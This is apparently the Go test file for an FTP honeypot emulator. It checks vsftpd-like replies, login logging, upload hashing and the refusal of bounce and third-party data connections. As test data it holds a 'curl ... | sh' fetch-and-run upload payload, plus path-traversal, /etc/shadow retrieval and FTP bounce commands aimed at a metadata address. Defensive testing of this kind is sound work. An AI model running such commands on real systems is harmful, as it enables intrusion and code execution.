package ftppot

import (
	"bufio"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"net/netip"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/harshagv/artex-mirage/internal/emulator/persona"
	"github.com/harshagv/artex-mirage/internal/emulator/potnet"
	"github.com/harshagv/artex-mirage/internal/event"
)

type memSink struct {
	mu  sync.Mutex
	evs []event.Event
}

func (m *memSink) Append(e event.Event) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.evs = append(m.evs, e)
	return nil
}

func (m *memSink) kind(k event.Kind) []event.Event {
	m.mu.Lock()
	defer m.mu.Unlock()
	var out []event.Event
	for _, e := range m.evs {
		if e.Kind == k {
			out = append(out, e)
		}
	}
	return out
}

func (m *memSink) closed(t *testing.T) event.Event {
	t.Helper()
	for end := time.Now().Add(5 * time.Second); time.Now().Before(end); time.Sleep(10 * time.Millisecond) {
		if c := m.kind(event.KindSessionClose); len(c) > 0 {
			return c[0]
		}
	}
	t.Fatal("no close recorded")
	return event.Event{}
}

func start(t *testing.T, cfg Config) (*Emulator, *memSink) {
	t.Helper()
	sink := &memSink{}
	cfg.Sink, cfg.Addr = sink, "127.0.0.1:0"
	if cfg.FailDelay == 0 {
		cfg.FailDelay = time.Millisecond
	}
	if cfg.DataTimeout == 0 {
		cfg.DataTimeout = 2 * time.Second
	}
	e, err := New(cfg)
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- e.Serve(ctx) }()
	<-e.Ready()
	t.Cleanup(func() { cancel(); <-done })
	return e, sink
}

type client struct {
	t *testing.T
	c net.Conn
	r *bufio.Reader
}

func connect(t *testing.T, e *Emulator) *client {
	t.Helper()
	c, err := net.Dial("tcp", e.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { c.Close() })
	cl := &client{t: t, c: c, r: bufio.NewReader(c)}
	if got := cl.reply(); got != Banner {
		t.Fatalf("banner %q", got)
	}
	return cl
}

// reply reads one reply, joining a multi-line one with \n.
func (cl *client) reply() string {
	cl.t.Helper()
	_ = cl.c.SetReadDeadline(time.Now().Add(5 * time.Second))
	var lines []string
	for {
		l, err := cl.r.ReadString('\n')
		if err != nil {
			cl.t.Fatalf("reading a reply: %v (have %q)", err, lines)
		}
		l = strings.TrimRight(l, "\r\n")
		lines = append(lines, l)
		if len(lines) == 1 && (len(l) < 4 || l[3] != '-') {
			return l
		}
		if len(lines) > 1 && len(l) >= 4 && l[:3] == lines[0][:3] && l[3] == ' ' {
			return strings.Join(lines, "\n")
		}
	}
}

func (cl *client) do(cmd string) string {
	cl.t.Helper()
	if _, err := io.WriteString(cl.c, cmd+"\r\n"); err != nil {
		cl.t.Fatal(err)
	}
	return cl.reply()
}

func (cl *client) login(user, pass string) {
	cl.t.Helper()
	if r := cl.do("USER " + user); r != "331 Please specify the password." {
		cl.t.Fatalf("USER: %q", r)
	}
	if r := cl.do("PASS " + pass); r != "230 Login successful." {
		cl.t.Fatalf("PASS: %q", r)
	}
}

// pasv opens a passive data connection.
func (cl *client) pasv() net.Conn {
	cl.t.Helper()
	r := cl.do("PASV")
	var a, b, c, d, p1, p2 int
	if _, err := fmt.Sscanf(r, "227 Entering Passive Mode (%d,%d,%d,%d,%d,%d).", &a, &b, &c, &d, &p1, &p2); err != nil {
		cl.t.Fatalf("PASV: %q", r)
	}
	dc, err := net.Dial("tcp", fmt.Sprintf("%d.%d.%d.%d:%d", a, b, c, d, p1<<8|p2))
	if err != nil {
		cl.t.Fatal(err)
	}
	cl.t.Cleanup(func() { dc.Close() })
	return dc
}

func creds() map[string]string { return map[string]string{"deploy": "Winter2026!"} }

func TestLoginLikeUbuntuVsftpd(t *testing.T) {
	e, sink := start(t, Config{AcceptCredentials: creds()})
	cl := connect(t, e)
	for cmd, want := range map[string]string{
		"SYST":         "530 Please login with USER and PASS.",
		"LIST":         "530 Please login with USER and PASS.",
		"AUTH TLS":     "530 Please login with USER and PASS.",
		"PASS x":       "503 Login with USER first.",
		"OPTS UTF8 ON": "200 Always in UTF8 mode.",
		"NOOP":         "200 NOOP ok.",
	} {
		if got := cl.do(cmd); got != want {
			t.Errorf("%s before login: %q; want %q", cmd, got, want)
		}
	}
	if got := cl.do("FEAT"); !strings.HasPrefix(got, "211-Features:") || !strings.HasSuffix(got, "211 End") {
		t.Errorf("FEAT: %q", got)
	}
	cl.do("USER anonymous")
	if got := cl.do("PASS guest@example.com"); got != "530 Login incorrect." {
		t.Errorf("anonymous: %q", got)
	}
	cl.login("deploy", "Winter2026!")
	for cmd, want := range map[string]string{
		"SYST":         "215 UNIX Type: L8",
		"PWD":          `257 "/home/deploy" is the current directory`,
		"USER root":    "530 Can't change to another user.",
		"TYPE I":       "200 Switching to Binary mode.",
		"CWD /etc":     "550 Failed to change directory.",
		"SIZE app.log": "213 " + strconv.FormatInt(persona.HomeEntries()[0].Size, 10),
		"DELE app.log": "550 Permission denied.",
		"XYZZY":        "500 Unknown command.",
	} {
		if got := cl.do(cmd); got != want {
			t.Errorf("%s: %q; want %q", cmd, got, want)
		}
	}
	if got := cl.do("CWD releases"); got != "250 Directory successfully changed." {
		t.Errorf("CWD releases: %q", got)
	}
	if got := cl.do("PWD"); got != `257 "/home/deploy/releases" is the current directory` {
		t.Errorf("PWD after CWD: %q", got)
	}
	cl.do("CDUP")
	if got := cl.do("QUIT"); got != "221 Goodbye." {
		t.Errorf("QUIT: %q", got)
	}
	if c := sink.closed(t); c.Detail["reason"] != "quit" {
		t.Errorf("close: %+v", c.Detail)
	}
	auth := sink.kind(event.KindAuthAttempt)
	if len(auth) != 2 || auth[0].Detail["user"] != "anonymous" || auth[0].Detail["accepted"] != "false" ||
		auth[1].Detail["password"] != "Winter2026!" || auth[1].Detail["accepted"] != "true" {
		t.Errorf("auth: %+v", auth)
	}
	for _, in := range sink.kind(event.KindSessionInput) {
		if strings.HasPrefix(strings.ToUpper(in.Detail["line"]), "PASS") {
			t.Errorf("a PASS line was recorded as input: %+v", in.Detail)
		}
	}
}

func TestTooManyWrongPasswordsCloses(t *testing.T) {
	e, sink := start(t, Config{})
	cl := connect(t, e)
	for i := 0; i < 3; i++ {
		cl.do("USER root")
		if got := cl.do("PASS toor"); got != "530 Login incorrect." {
			t.Fatalf("try %d: %q", i, got)
		}
	}
	if _, err := cl.r.ReadString('\n'); err != io.EOF {
		t.Errorf("still open after 3 failures: %v", err)
	}
	if c := sink.closed(t); c.Detail["reason"] != "login_fails_exceeded" {
		t.Errorf("close: %+v", c.Detail)
	}
}

func TestListAndRetrieveThePersonasHome(t *testing.T) {
	e, _ := start(t, Config{AcceptCredentials: creds()})
	cl := connect(t, e)
	cl.login("deploy", "Winter2026!")

	dc := cl.pasv()
	if got := cl.do("LIST"); got != "150 Here comes the directory listing." {
		t.Fatalf("LIST: %q", got)
	}
	listing, _ := io.ReadAll(dc)
	if got := cl.reply(); got != "226 Directory send OK." {
		t.Errorf("after LIST: %q", got)
	}
	lines := strings.Split(strings.TrimSuffix(string(listing), "\r\n"), "\r\n")
	entries := persona.HomeEntries()
	if len(lines) != len(entries) {
		t.Fatalf("LIST:\n%s", listing)
	}
	for i, en := range entries {
		if !strings.HasSuffix(lines[i], " "+en.Name) || (en.Dir != strings.HasPrefix(lines[i], "d")) {
			t.Errorf("line %d %q for %+v", i, lines[i], en.Name)
		}
	}

	dc = cl.pasv()
	cl.do("NLST")
	names, _ := io.ReadAll(dc)
	cl.reply()
	if string(names) != "app.log\r\nbackup\r\ndeploy.sh\r\nreleases\r\n" {
		t.Errorf("NLST: %q", names)
	}

	dc = cl.pasv()
	if got := cl.do("RETR deploy.sh"); !strings.HasPrefix(got, "150 Opening ASCII mode data connection for deploy.sh (") {
		t.Fatalf("RETR: %q", got)
	}
	body, _ := io.ReadAll(dc)
	if got := cl.reply(); got != "226 Transfer complete." {
		t.Errorf("after RETR: %q", got)
	}
	if string(body) != entries[2].Content {
		t.Errorf("deploy.sh = %q", body)
	}
	if got := cl.do("RETR /etc/shadow"); got != "550 Failed to open file." {
		t.Errorf("RETR /etc/shadow: %q", got)
	}
	if got := cl.do("LIST"); got != "425 Use PORT or PASV first." {
		t.Errorf("LIST without a data connection: %q", got)
	}
}

func TestAnUploadIsHashedNotKept(t *testing.T) {
	e, sink := start(t, Config{AcceptCredentials: creds(), MaxUploadBytes: 64})
	cl := connect(t, e)
	cl.login("deploy", "Winter2026!")

	payload := "#!/bin/sh\ncurl http://198.51.100.7/x | sh\n"
	dc := cl.pasv()
	if got := cl.do("STOR x.sh"); got != "150 Ok to send data." {
		t.Fatalf("STOR: %q", got)
	}
	_, _ = io.WriteString(dc, payload)
	dc.Close()
	if got := cl.reply(); got != "226 Transfer complete." {
		t.Errorf("after STOR: %q", got)
	}
	sum := sha256.Sum256([]byte(payload))
	up := sink.kind(event.KindFileUpload)
	if len(up) != 1 || up[0].Detail["sha256"] != hex.EncodeToString(sum[:]) ||
		up[0].Detail["bytes"] != strconv.Itoa(len(payload)) || up[0].Detail["file"] != "x.sh" {
		t.Fatalf("upload record: %+v", up)
	}
	if strings.Contains(fmt.Sprint(up[0].Detail), "curl") {
		t.Errorf("the upload's content reached the record: %+v", up[0].Detail)
	}
	// It is listed afterwards, as a real server would.
	dc = cl.pasv()
	cl.do("NLST")
	names, _ := io.ReadAll(dc)
	cl.reply()
	if !strings.Contains(string(names), "x.sh\r\n") {
		t.Errorf("NLST after upload: %q", names)
	}

	// Over the cap: refused, recorded as truncated.
	dc = cl.pasv()
	cl.do("STOR big.bin")
	_, _ = io.WriteString(dc, strings.Repeat("Z", 1000))
	dc.Close()
	if got := cl.reply(); !strings.HasPrefix(got, "552 ") {
		t.Errorf("oversize STOR: %q", got)
	}
	if up := sink.kind(event.KindFileUpload); len(up) != 2 || up[1].Detail["truncated"] != "true" || up[1].Detail["bytes"] != "65" {
		t.Errorf("oversize record: %+v", up)
	}
	if got := cl.do("STOR ../../etc/cron.d/x"); got != "553 Could not create file." {
		t.Errorf("STOR outside home: %q", got)
	}
}

func TestUploadsPerSessionAreCapped(t *testing.T) {
	e, sink := start(t, Config{AcceptCredentials: creds()})
	cl := connect(t, e)
	cl.login("deploy", "Winter2026!")
	for i := 0; i < maxUploads; i++ {
		dc := cl.pasv()
		cl.do(fmt.Sprintf("STOR f%d", i))
		_, _ = io.WriteString(dc, "x")
		dc.Close()
		cl.reply()
	}
	if got := cl.do("STOR one-more"); !strings.HasPrefix(got, "552 ") {
		t.Errorf("upload %d: %q", maxUploads+1, got)
	}
	if d := sink.kind(event.KindRequestDenied); len(d) != 1 || d[0].Detail["reason"] != "upload_limit_reached" {
		t.Errorf("denials: %+v", d)
	}
}

// TestActiveModeNeverDials is the safety property: a listener waits on the
// exact address PORT names, and nothing ever connects to it.
func TestActiveModeNeverDials(t *testing.T) {
	e, sink := start(t, Config{AcceptCredentials: creds()})
	trap, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer trap.Close()
	dialled := make(chan net.Addr, 4)
	go func() {
		for {
			c, err := trap.Accept()
			if err != nil {
				return
			}
			dialled <- c.RemoteAddr()
			c.Close()
		}
	}()
	port := trap.Addr().(*net.TCPAddr).Port

	cl := connect(t, e)
	cl.login("deploy", "Winter2026!")
	if got := cl.do(fmt.Sprintf("PORT 127,0,0,1,%d,%d", port>>8, port&0xff)); got != "200 PORT command successful. Consider using PASV." {
		t.Fatalf("PORT: %q", got)
	}
	if got := cl.do("LIST"); got != "425 Failed to establish connection." {
		t.Errorf("LIST in active mode: %q", got)
	}
	if got := cl.do(fmt.Sprintf("EPRT |1|127.0.0.1|%d|", port)); got != "200 EPRT command successful. Consider using EPSV." {
		t.Fatalf("EPRT: %q", got)
	}
	if got := cl.do("RETR app.log"); got != "425 Failed to establish connection." {
		t.Errorf("RETR in active mode: %q", got)
	}
	// The bounce: someone else's address, and a privileged port.
	for cmd, want := range map[string]string{
		"PORT 8,8,8,8,31,144":         "500 Illegal PORT command.", // 8080: refused as a bounce, not as privileged
		"EPRT |1|10.0.0.5|6379|":      "500 Illegal PORT command.",
		"PORT 8,8,8,8,0,80":           "500 Illegal PORT command.",
		"EPRT |1|169.254.169.254|80|": "500 Illegal PORT command.",
		"PORT 127,0,0,1,0,25":         "500 Illegal PORT command.",
		"PORT 1,2,3":                  "500 Illegal PORT command.",
		"EPRT |3|x|1|":                "500 Bad EPRT command.",
	} {
		if got := cl.do(cmd); got != want {
			t.Errorf("%s: %q; want %q", cmd, got, want)
		}
	}
	select {
	case from := <-dialled:
		t.Fatalf("the emulator connected out, from %v", from)
	case <-time.After(500 * time.Millisecond):
	}
	reasons := map[string]int{}
	for _, d := range sink.kind(event.KindRequestDenied) {
		reasons[d.Detail["reason"]]++
	}
	if reasons["ftp_bounce"] != 4 || reasons["active_mode_not_dialed"] != 3 {
		t.Errorf("denials by reason: %v", reasons)
	}
}

// TestPassiveRefusesAThirdParty: the data connection must come from the
// control connection's IP. The session's peer is set to a documentation
// address, so the test's own connection is the third party.
func TestPassiveRefusesAThirdParty(t *testing.T) {
	sink := &memSink{}
	got := make(chan string, 1)
	e := &Emulator{cfg: Config{DataTimeout: 300 * time.Millisecond}.withDefaults()}
	srv, err := potnet.New(potnet.Config{Service: Service, Addr: "127.0.0.1:0", Sink: sink}, func(_ context.Context, s *potnet.Session) {
		ss := &session{e: e, s: s, peer: netip.MustParseAddr("192.0.2.9"), local: netip.MustParseAddr("127.0.0.1"), authed: "deploy", cwd: "/home/deploy"}
		ss.r = bufio.NewReader(s)
		_ = ss.cmdPasv(false)
		line, _ := ss.r.ReadString('\n') // the test's go-ahead
		_ = line
		c, fail := ss.dataConn()
		if c != nil {
			c.Close()
		}
		got <- fail
	})
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	go srv.Serve(ctx)
	<-srv.Ready()
	ctrl, _ := net.Dial("tcp", srv.Addr().String())
	defer ctrl.Close()
	r := bufio.NewReader(ctrl)
	line, _ := r.ReadString('\n')
	var a, b, c, d, p1, p2 int
	if _, err := fmt.Sscanf(line, "227 Entering Passive Mode (%d,%d,%d,%d,%d,%d).", &a, &b, &c, &d, &p1, &p2); err != nil {
		t.Fatalf("PASV: %q", line)
	}
	intruder, err := net.Dial("tcp", fmt.Sprintf("127.0.0.1:%d", p1<<8|p2))
	if err == nil {
		defer intruder.Close()
	}
	_, _ = io.WriteString(ctrl, "go\n")
	if fail := <-got; fail != "425 Failed to establish connection." {
		t.Errorf("the third party's connection was used (reply %q)", fail)
	}
	if den := sink.kind(event.KindRequestDenied); len(den) != 1 || den[0].Detail["reason"] != "pasv_foreign_peer" {
		t.Errorf("denials: %+v", den)
	}
}

func TestPassivePortRangeAndAddress(t *testing.T) {
	if _, err := New(Config{Sink: &memSink{}, PasvAddress: "::1"}); err == nil {
		t.Error("an IPv6 PasvAddress was accepted")
	}
	for _, r := range [][2]int{{10, 5}, {0, 5}, {5, 70000}} {
		if _, err := New(Config{Sink: &memSink{}, PasvMinPort: r[0], PasvMaxPort: r[1]}); err == nil {
			t.Errorf("range %v accepted", r)
		}
	}
	probe, _ := net.Listen("tcp", "127.0.0.1:0")
	lo := probe.Addr().(*net.TCPAddr).Port
	probe.Close()
	e, _ := start(t, Config{AcceptCredentials: creds(), PasvAddress: "203.0.113.5", PasvMinPort: lo, PasvMaxPort: lo})
	cl := connect(t, e)
	cl.login("deploy", "Winter2026!")
	want := fmt.Sprintf("227 Entering Passive Mode (203,0,113,5,%d,%d).", lo>>8, lo&0xff)
	if got := cl.do("PASV"); got != want {
		t.Errorf("PASV: %q; want %q", got, want)
	}
	if got := cl.do("EPSV"); got != fmt.Sprintf("229 Entering Extended Passive Mode (|||%d|)", lo) {
		t.Errorf("EPSV: %q", got)
	}
}

func TestLimits(t *testing.T) {
	e, sink := start(t, Config{MaxLineBytes: 32})
	cl := connect(t, e)
	if got := cl.do("USER " + strings.Repeat("a", 100)); got != "500 Input line too long." {
		t.Errorf("long line: %q", got)
	}
	if c := sink.closed(t); c.Detail["reason"] != "session_input_line_too_long" {
		t.Errorf("close: %+v", c.Detail)
	}
}

func FuzzParsePort(f *testing.F) {
	for _, s := range []string{"127,0,0,1,4,1", "|1|127.0.0.1|1025|", "|2|::1|80|", "!1!1.2.3.4!9!", "1,2,3,4,0,0", "||||", "|1|1.2.3.4|99999|"} {
		f.Add(s, s[0] == '|' || s[0] == '!')
	}
	f.Fuzz(func(t *testing.T, s string, extended bool) {
		ap, ok := parsePort(s, extended)
		if ok && (ap.Port() == 0 || !ap.Addr().IsValid()) {
			t.Fatalf("%q parsed to %v", s, ap)
		}
	})
}
